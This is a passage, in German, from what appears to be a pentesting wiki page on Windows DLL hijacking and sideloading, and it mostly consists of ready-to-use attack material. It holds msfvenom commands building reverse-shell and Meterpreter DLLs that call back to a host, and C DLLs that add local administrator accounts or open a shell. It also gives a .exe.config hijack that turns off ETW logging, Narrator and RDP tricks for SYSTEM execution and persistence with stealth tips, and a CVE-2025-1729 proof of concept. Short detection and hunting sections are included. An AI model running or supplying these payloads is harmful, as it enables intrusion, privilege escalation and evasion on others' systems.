    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Beispiel für die praktische Anwendung
- Platzieren Sie eine schädliche xmllite.dll (die die erforderlichen Funktionen exportiert oder Aufrufe an die echte DLL weiterleitet) in Ihrem DllPath-Verzeichnis.
- Starten Sie mit der oben beschriebenen Technik eine signierte Binärdatei, von der bekannt ist, dass sie xmllite.dll anhand ihres Namens sucht. Der Loader löst den Import über den angegebenen DllPath auf und lädt Ihre DLL per Sideloading.

Diese Technik wurde in realen Angriffen beobachtet, bei denen sie mehrstufige Sideloading-Ketten ermöglicht: Ein initialer Launcher legt eine Hilfs-DLL ab und startet anschließend eine von Microsoft signierte Binärdatei, bei der DLL-Hijacking möglich ist, mit einem benutzerdefinierten DllPath. Dadurch wird das Laden der DLL des Angreifers aus einem Staging-Verzeichnis erzwungen.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>.NET-AppDomainManager-Hijacking über `.exe.config`

Bei Zielen mit **.NET Framework** kann Sideloading **vor `Main()`** erfolgen, ohne den Speicher zu patchen, indem die neben der Anwendung liegende Datei **`.exe.config`** ausgenutzt wird. Statt sich nur auf die Win32-DLL-Suchreihenfolge zu verlassen, platziert der Angreifer eine legitime .NET-EXE neben einer schädlichen Konfigurationsdatei und einer oder mehreren vom Angreifer kontrollierten Assemblies.

So funktioniert die Kette:<sup>[[15]](#references)[[22]](#references)</sup>
1. Die Host-EXE startet und die **CLR liest `<exe>.config`**.
2. Die Konfiguration setzt **`<appDomainManagerAssembly>`** und **`<appDomainManagerType>`**, sodass die Laufzeitumgebung einen vom Angreifer kontrollierten `AppDomainManager` instanziiert.
3. Der schädliche Manager erhält **Codeausführung vor `Main()`** innerhalb des vertrauenswürdigen Host-Prozesses.
4. Dieselbe Konfiguration kann die CLR dazu zwingen, zuerst lokale Assemblies aufzulösen (beispielsweise `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`), und kann die Validierung und Telemetrie der Laufzeitumgebung abschwächen, ohne Inline-Patching einzusetzen.

Muster aus Angriffskampagnen (die genaue Verschachtelung kann je nach Direktive / CLR-Version variieren):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Warum das nützlich ist:
- **`<probing privatePath="."/>`** beschränkt die Assembly-Auflösung auf das Anwendungsverzeichnis und macht den Ordner damit zu einer vorhersehbaren Sideloading-Möglichkeit.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** verlagern die Ausführung während der CLR-Initialisierung in vom Angreifer kontrollierten Code, bevor die legitime Anwendungslogik ausgeführt wird.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** kann einer Anwendung mit vollem Vertrauensstatus ermöglichen, unsignierte oder manipulierte Assemblies zu laden, ohne dass die Strong-Name-Validierung fehlschlägt.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** verhindert Publisher-Policy-Umleitungen auf neuere Assemblies.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** macht die Auswahl der Runtime besser vorhersagbar.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** ist besonders interessant, weil die **CLR ihre eigene ETW-Sichtbarkeit** über die Konfiguration deaktiviert, statt dass das Implantat `EtwEventWrite` im Speicher patcht.

In jüngeren Kampagnen beobachtetes Vorgehensmuster:
- Phase 1 legt `setup.exe`, `setup.exe.config` und lokale Assemblies ab.
- Phase 2 kopiert sie in einen glaubwürdig wirkenden **AppData-Update**-Ordner, benennt die Host-Datei beispielsweise in `update.exe` um und startet sie über eine **geplante Aufgabe** erneut.
- Phase 3 überprüft den Ausführungskontext (beispielsweise, ob wie erwartet `svchost.exe` von der Aufgabenplanung der übergeordnete Prozess ist), bevor die endgültige RAT-DLL bzw. ihr Export geladen wird.

Ansätze für die Suche:
- Signierte oder anderweitig legitime **.NET-Programmdateien**, die mit verdächtigen benachbarten **`.config`**-Dateien an Orten ausgeführt werden, die für Benutzer beschreibbar sind.
- `.config`-Dateien, die **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** oder **`etwEnable enabled="false"`** enthalten.
- Geplante Aufgaben, die umbenannte Update-Binärdateien aus **`%LOCALAPPDATA%`** oder anwendungsspezifischen `\bin\update\`-Verzeichnissen erneut starten.
- Eltern-Kind-Prozessketten, in denen eine geplante Aufgabe einen vertrauenswürdigen .NET-Host startet, der unmittelbar Assemblies eines anderen Anbieters aus seinem eigenen Verzeichnis lädt.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Ausnahmen von der DLL-Suchreihenfolge laut Windows-Dokumentation

In der Windows-Dokumentation werden bestimmte Ausnahmen von der standardmäßigen DLL-Suchreihenfolge genannt:

- Wenn das System auf eine **DLL stößt, deren Name mit dem einer bereits in den Speicher geladenen DLL übereinstimmt**, umgeht es die übliche Suche. Stattdessen prüft es zunächst auf eine Umleitung und ein Manifest und greift anschließend standardmäßig auf die bereits im Speicher befindliche DLL zurück. **In diesem Fall führt das System keine Suche nach der DLL durch**.
- Wenn die DLL für die aktuelle Windows-Version als **bekannte DLL** eingestuft ist, verwendet das System seine Version dieser bekannten DLL sowie alle von ihr abhängigen DLLs und **überspringt den Suchvorgang**. Der Registrierungsschlüssel **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** enthält eine Liste dieser bekannten DLLs.
- Falls eine **DLL Abhängigkeiten hat**, wird nach diesen abhängigen DLLs so gesucht, als wären sie nur durch ihre **Modulnamen** angegeben worden – unabhängig davon, ob die ursprüngliche DLL über einen vollständigen Pfad identifiziert wurde.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Rechteausweitung

**Voraussetzungen**:

- Einen Prozess identifizieren, der mit **anderen Berechtigungen** ausgeführt wird oder werden wird (horizontale oder laterale Bewegung) und dem **eine DLL fehlt**.
- Sicherstellen, dass **Schreibzugriff** auf ein **Verzeichnis** besteht, in dem nach der **DLL** **gesucht wird**. Dies kann das Verzeichnis der ausführbaren Datei oder ein Verzeichnis im Systempfad sein.

Diese Voraussetzungen sind standardmäßig selten erfüllt: Privilegierten ausführbaren Dateien fehlen normalerweise keine DLL-Abhängigkeiten, und Standardbenutzer können üblicherweise nicht in Verzeichnisse des Systemsuchpfads schreiben. In falsch konfigurierten Umgebungen können dennoch beide Bedingungen vorliegen.\
Wenn die Voraussetzungen erfüllt sind, sieh dir das Projekt [UACME](https://github.com/hfiref0x/UACME) an. Obwohl sein Hauptziel die Umgehung der UAC ist, enthält es DLL-Hijacking-PoCs für bestimmte Windows-Versionen, die sich oft an das gefundene beschreibbare Verzeichnis anpassen lassen.

Beachte, dass du **deine Berechtigungen für einen Ordner überprüfen** kannst, indem du Folgendes ausführst:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Und **überprüfe die Berechtigungen aller Ordner in PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Du kannst auch die Importe einer ausführbaren Datei und die Exporte einer DLL mit Folgendem überprüfen:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Eine vollständige Anleitung dazu, wie du **DLL Hijacking zur Rechteausweitung ausnutzt**, wenn du Schreibrechte für einen **System-Path-Ordner** hast, findest du hier:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Automatisierte Tools

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)prüft, ob du Schreibrechte für einen Ordner im System-PATH hast.\
Weitere interessante automatisierte Tools zum Aufspüren dieser Schwachstelle sind die **PowerSploit-Funktionen**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ und _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Beispiel

Wenn du ein ausnutzbares Szenario findest, ist eines der wichtigsten Dinge für eine erfolgreiche Ausnutzung, **eine DLL zu erstellen, die mindestens alle Funktionen exportiert, die die ausführbare Datei aus ihr importiert**. Beachte außerdem, dass DLL Hijacking nützlich ist, um [von Medium Integrity auf High Integrity zu wechseln **(unter Umgehung der UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) oder von [ **High Integrity zu SYSTEM**](../index.html#from-high-integrity-to-system)**.** Ein Beispiel dafür, **wie du eine gültige DLL erstellst**, findest du in dieser Untersuchung zu DLL Hijacking für die Ausführung: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Außerdem findest du im **nächsten Abschnit**t einige **grundlegende DLL-Codebeispiele**, die als **Vorlagen** oder zum Erstellen einer **DLL mit exportierten, nicht benötigten Funktionen** nützlich sein können.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Erstellen und Kompilieren von DLLs**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL-Proxifizierung**

Grundsätzlich ist ein **DLL-Proxy** eine DLL, die **beim Laden deinen Schadcode ausführen** kann, aber auch die erwarteten Funktionen **bereitstellen** und **funktionieren** kann wie **erwartet**, indem sie **alle Aufrufe an die echte Bibliothek weiterleitet**.

Mit dem Tool [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) oder [**Spartacus**](https://github.com/Accenture/Spartacus) kannst du **eine ausführbare Datei angeben und die Bibliothek auswählen**, für die du einen Proxy erstellen möchtest, und **eine Proxy-DLL erzeugen** oder **die DLL angeben** und **eine Proxy-DLL erzeugen**.

### **Meterpreter**

**Reverse Shell erhalten (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Einen Meterpreter (x86) erhalten:**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Einen Benutzer erstellen (x86; ich habe keine x64-Version gesehen):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Deine eigene

In vielen Fällen muss die von dir kompilierte DLL **jede Funktion exportieren, die der betroffene Prozess importiert**. Fehlt ein erforderlicher Export, kann die Binärdatei ihn nicht auflösen und der Exploit schlägt fehl.

<details>
<summary>C-DLL-Vorlage (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>C++-DLL-Beispiel mit Benutzererstellung</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternative C-DLL mit Thread-Einstiegspunkt</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>NativeAOT-DLL mit durch Exporte ausgelöster Initialisierung

Eine eigenständige **.NET NativeAOT Shared Library** kann als platzierte native DLL verwendet werden, ohne ein explizites `DllMain` zu implementieren. Statische C#-Methoden werden mit `[UnmanagedCallersOnly(EntryPoint = "...")]` exportiert; wenn der native Host einen dieser vom Compiler erzeugten Einstiegspunkte aufruft, initialisiert NativeAOT das Modul, und eine `[ModuleInitializer]`-Methode wird ausgeführt, bevor der exportierte C#-Methodenkörper ausgeführt wird. Für die Ausgabe ist keine separat installierte .NET-Laufzeit erforderlich.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

Die DLL benötigt weiterhin die **Exportnamen und ABI-kompatiblen Signaturen**, die der ausgewählte Host tatsächlich aufruft. Minimale Stubs können ausreichen, um die Initialisierung auszulösen; fehlende Exporte können jedoch das Laden verhindern, und eine falsche Signatur kann den Aufruf beschädigen. Die Importe des Hosts sollten aufgelistet und das Ergebnis mit `dumpbin /exports payload.dll` überprüft werden, bevor die Ausgabedatei in den vom Host erwarteten Abhängigkeitsnamen umbenannt wird.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimale exportierte NativeAOT-DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Konfigurieren Sie das Projekt als eigenständige native Shared Library für Windows:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Platziere die umbenannte DLL neben der kopierten, anfälligen ausführbaren Datei und starte das Host-Programm über den Codepfad, der den kompatiblen Export aufruft. Dieser Initialisierungsansatz vermeidet es, komplexe Aufgaben direkt in `DllMain` auszuführen. Die Voraussetzungen für das Sideloading bleiben jedoch unverändert: Der Loader muss die Abhängigkeit anhand ihres Namens auflösen, das Anwendungsverzeichnis auswählen und darf sie nicht zuvor über KnownDLLs, ein bereits geladenes Modul, SxS-Umleitung oder restriktive `LOAD_LIBRARY_SEARCH_*`-Flags finden.<sup>[[26]](#references)[[30]](#references)</sup>

Herkömmliche native Vorlagen findest du unter [Windows-C-Payloads](../windows-c-payloads.md). Eine per Sideloading geladene erste Stufe kann anschließend [Process Hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) durchführen. Das ist jedoch eine eigenständige Injektionstechnik und kein Teil der DLL-Auflösung.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Erkennung: Bibliotheksladevorgänge mit DLL-Maskierung

Elastic Defend 9.5.0 ergänzt ein Bibliotheksladeereignis um `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`, wenn die geladene Datei nicht von Microsoft signiert ist und ihr Dateiname mit einem Namen aus dem von Elastic zwischengespeicherten Verzeichnis der Windows-/System-DLLs übereinstimmt. Dadurch werden die Analyse des Dateinamenverzeichnisses, des Systempfads und der Signatur in den Endpoint-Sensor verlagert; die zentrale EQL-Abfrage lässt sich daher auf Folgendes reduzieren:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Betrachte die Anreicherung als wichtigen Ansatzpunkt, nicht als alleinigen Beweis. Das Vertrauen in den Befund steigt, wenn ein signierter Host die DLL aus seinem eigenen **für Benutzer beschreibbaren** Verzeichnis lädt, die DLL unsigniert oder nicht vertrauenswürdig ist und `dll.Ext.relative_file_creation_time` zeigt, dass sie kurz vor dem Laden erstellt wurde. Beschränke Ausnahmen auf die genaue Kombination aus Herausgeber, Host-Prozess und Installationspfad; unterdrücke einen kollidierenden DLL-Namen nicht global, da legitime Installationsprogramme und Anwendungen eigene Bibliotheken mit systemähnlichen Namen mitliefern können.<sup>[[26]](#references)</sup>

Auf Sensoren ohne diese Anreicherung lässt sich das Verhalten näherungsweise erkennen, indem ein kollidierender DLL-Name mit einem Ladepfad außerhalb der Systemverzeichnisse, einer fehlenden oder nicht vertrauenswürdigen Microsoft-Signatur und einem kurzen Zeitraum zwischen Dateierstellung und Laden korreliert wird. Dafür sind ein gepflegtes Verzeichnis von DLL-Namen und eng gefasste Ausnahmen für `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` und andere genehmigte Bereitstellungspfade erforderlich.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Fallstudie: Hijacking der OneCore-TTS-Lokalisierungs-DLL von Narrator (Barrierefreiheit/assistive Technologien)

Windows Narrator.exe sucht beim Start weiterhin nach einer vorhersagbaren, sprachspezifischen Lokalisierungs-DLL, die für die Ausführung beliebigen Codes und zur Persistenz missbraucht werden kann.<sup>[[7]](#references)</sup>

Wichtige Fakten
- Suchpfad (aktuelle Builds): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Älterer Pfad (ältere Builds): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Wenn am OneCore-Pfad eine für den Angreifer beschreibbare DLL vorhanden ist, wird sie geladen und `DllMain(DLL_PROCESS_ATTACH)` ausgeführt. Es sind keine Exports erforderlich.

Aufspüren mit Procmon
- Filter: `Process Name is Narrator.exe` und `Operation is Load Image` oder `CreateFile`.
- Starte Narrator und beobachte den versuchten Ladevorgang vom oben genannten Pfad.

Minimale DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC-Stille
- Ein naives DLL-Hijacking macht sich durch Sprachausgabe oder eine hervorgehobene Benutzeroberfläche bemerkbar. Um unauffällig zu bleiben, zähle beim Anhängen die Threads von Narrator auf, öffne den Hauptthread (`OpenThread(THREAD_SUSPEND_RESUME)`) und halte ihn mit `SuspendThread` an; fahre in deinem eigenen Thread fort. Den vollständigen Code findest du im PoC.<sup>[[8]](#references)</sup>

Auslösung und Persistenz über die Barrierefreiheitskonfiguration
- Benutzerkontext (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Mit der obigen Konfiguration lädt der Start von Narrator die platzierte DLL. Drücke auf dem sicheren Desktop (Anmeldebildschirm) STRG+WIN+EINGABE, um Narrator zu starten; deine DLL wird auf dem sicheren Desktop als SYSTEM ausgeführt.

Durch RDP ausgelöste SYSTEM-Ausführung (laterale Bewegung)
- Klassische RDP-Sicherheitsschicht zulassen: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Stelle eine RDP-Verbindung zum Host her und drücke auf dem Anmeldebildschirm STRG+WIN+EINGABE, um Narrator zu starten; deine DLL wird auf dem sicheren Desktop als SYSTEM ausgeführt.
- Die Ausführung endet, wenn die RDP-Sitzung geschlossen wird – injiziere den Code oder migriere daher umgehend.

Eigene Barrierefreiheitsanwendung mitbringen (BYOA)
- Du kannst einen Registrierungseintrag eines integrierten Accessibility Tool (AT) klonen (z. B. CursorIndicator), ihn so bearbeiten, dass er auf eine beliebige Binärdatei oder DLL verweist, ihn importieren und anschließend `configuration` auf den Namen dieses AT setzen. Dadurch wird die Ausführung beliebigen Codes über das Barrierefreiheitsframework vermittelt.

Hinweise
- Das Schreiben nach `%windir%\System32` und das Ändern von HKLM-Werten erfordert Administratorrechte.
- Die gesamte Payload-Logik kann in `DLL_PROCESS_ATTACH` liegen; Exporte sind nicht erforderlich.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Fallstudie: CVE-2025-1729 – Rechteausweitung durch TPQMAssistant.exe

Dieser Fall demonstriert **Phantom DLL Hijacking** in Lenovos TrackPoint Quick Menu (`TPQMAssistant.exe`), erfasst als **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Details zur Schwachstelle

- **Komponente**: `TPQMAssistant.exe` unter `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Geplante Aufgabe**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` wird täglich um 9:30 Uhr im Kontext des angemeldeten Benutzers ausgeführt.
- **Verzeichnisberechtigungen**: Für `CREATOR OWNER` beschreibbar, sodass lokale Benutzer beliebige Dateien dort ablegen können.
- **DLL-Suchverhalten**: Versucht zuerst, `hostfxr.dll` aus seinem Arbeitsverzeichnis zu laden, und protokolliert „NAME NOT FOUND“, wenn die Datei fehlt. Das zeigt, dass die Suche im lokalen Verzeichnis Vorrang hat.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementierung des Exploits

Ein Angreifer kann eine bösartige `hostfxr.dll`-Stub-Datei im selben Verzeichnis platzieren und die fehlende DLL ausnutzen, um Code im Kontext des Benutzers auszuführen:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Angriffsablauf

1. Lege als Standardbenutzer `hostfxr.dll` in `C:\ProgramData\Lenovo\TPQM\Assistant\` ab.
2. Warte, bis die geplante Aufgabe um 9:30 Uhr im Kontext des aktuellen Benutzers ausgeführt wird.
3. Wenn bei der Ausführung der Aufgabe ein Administrator angemeldet ist, läuft die schädliche DLL in der Sitzung des Administrators mit mittlerer Integritätsstufe.
4. Verkette gängige UAC-Bypass-Techniken, um von der mittleren Integritätsstufe zu SYSTEM-Berechtigungen zu gelangen.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Fallstudie: MSI-CustomAction-Dropper + DLL-Side-Loading über einen signierten Host (wsc_proxy.exe)

Angreifer kombinieren MSI-basierte Dropper häufig mit DLL-Side-Loading, um Payloads unter einem vertrauenswürdigen, signierten Prozess auszuführen.<sup>[[10]](#references)</sup>

Überblick über die Angriffskette
- Der Benutzer lädt ein MSI herunter. Während der Installation über die grafische Oberfläche wird unbemerkt eine CustomAction ausgeführt (z. B. LaunchApplication oder eine VBScript-Aktion), die die nächste Stufe aus eingebetteten Ressourcen rekonstruiert.
- Der Dropper schreibt eine legitime, signierte EXE und eine schädliche DLL in dasselbe Verzeichnis (Beispielpaar: Avast-signierte wsc_proxy.exe + vom Angreifer kontrollierte wsc.dll).
- Wenn die signierte EXE gestartet wird, lädt Windows aufgrund der DLL-Suchreihenfolge zuerst wsc.dll aus dem Arbeitsverzeichnis. Dadurch wird Angreifercode unter einem signierten übergeordneten Prozess ausgeführt (ATT&CK T1574.001).

MSI-Analyse (worauf zu achten ist)
- CustomAction-Tabelle:
  - Suche nach Einträgen, die ausführbare Dateien oder VBScript ausführen. Beispiel für ein verdächtiges Muster: LaunchApplication führt eine eingebettete Datei im Hintergrund aus.
  - Untersuche in Orca (Microsoft Orca.exe) die Tabellen CustomAction, InstallExecuteSequence und Binary.
- Eingebettete/aufgeteilte Payloads im MSI-CAB:
  - Administrative Extraktion: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Oder verwende lessmsi: lessmsi x package.msi C:\out
  - Suche nach mehreren kleinen Fragmenten, die von einer VBScript-CustomAction aneinandergehängt und entschlüsselt werden. Typischer Ablauf:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktisches Sideloading mit wsc_proxy.exe
- Legen Sie diese beiden Dateien im selben Ordner ab:
  - wsc_proxy.exe: legitimer, signierter Host (Avast). Der Prozess versucht, wsc.dll anhand ihres Namens aus seinem Verzeichnis zu laden.
  - wsc.dll: Angreifer-DLL. Wenn keine bestimmten Exporte erforderlich sind, kann DllMain ausreichen; andernfalls erstellen Sie eine Proxy-DLL und leiten die erforderlichen Exporte an die Originalbibliothek weiter, während die Payload in DllMain ausgeführt wird.
- Erstellen Sie eine minimale DLL-Payload:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Wenn Exporte erforderlich sind, verwenden Sie ein Proxying-Framework (z. B. DLLirant/Spartacus), um eine weiterleitende DLL zu erzeugen, die auch Ihre Payload ausführt.

- Diese Technik beruht auf der Auflösung von DLL-Namen durch die Host-Binärdatei. Wenn der Host absolute Pfade oder sichere Lade-Flags verwendet (z. B. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), kann das Hijacking fehlschlagen.
- KnownDLLs, SxS und weitergeleitete Exporte können die Suchreihenfolge beeinflussen und müssen bei der Auswahl der Host-Binärdatei und der Exportmenge berücksichtigt werden.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Signierte Dreiergruppen + verschlüsselte Payloads (ShadowPad-Fallstudie)

